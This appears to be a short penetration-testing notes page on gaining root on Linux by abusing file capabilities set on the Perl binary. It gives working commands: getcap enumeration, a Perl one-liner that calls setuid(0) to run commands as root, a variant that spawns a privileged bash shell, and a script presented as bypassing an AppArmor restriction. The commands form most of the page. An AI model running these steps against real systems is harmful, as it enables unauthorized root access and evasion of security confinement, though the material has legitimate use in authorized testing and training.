---
icon: spinner
---

# Capabilities (Perl) - Linux Privilege Escalation

### Exploiting **capabilities** on Perl

{% embed url="https://gtfobins.github.io/gtfobins/perl/#capabilities" %}

List available **capabilities**:

```bash
getcap -r / 2>/dev/null
```

We note that `perl` has special permissions.

<figure><img src="../../.gitbook/assets/image (705).png" alt=""><figcaption></figcaption></figure>

**Execute a command as root**

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "whoami";'
```

We get **root**.

<figure><img src="../../.gitbook/assets/image (706).png" alt=""><figcaption></figcaption></figure>

### AppArmor Bypass

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash -p";'
```

<figure><img src="../../.gitbook/assets/image (707).png" alt=""><figcaption></figcaption></figure>

The `/usr/bin/perl` binary is restricted by **AppArmor**

<figure><img src="../../.gitbook/assets/image (708).png" alt=""><figcaption></figcaption></figure>

Use a known [AppArmor bug](https://bugs.launchpad.net/zope3/+bug/191143) to bypass the restriction by creating a script:

```basic
#!/usr/bin/perl
use POSIX qw(setuid);
POSIX::setuid(0);
exec "/bin/bash";
```

<figure><img src="../../.gitbook/assets/image (710).png" alt=""><figcaption></figcaption></figure>
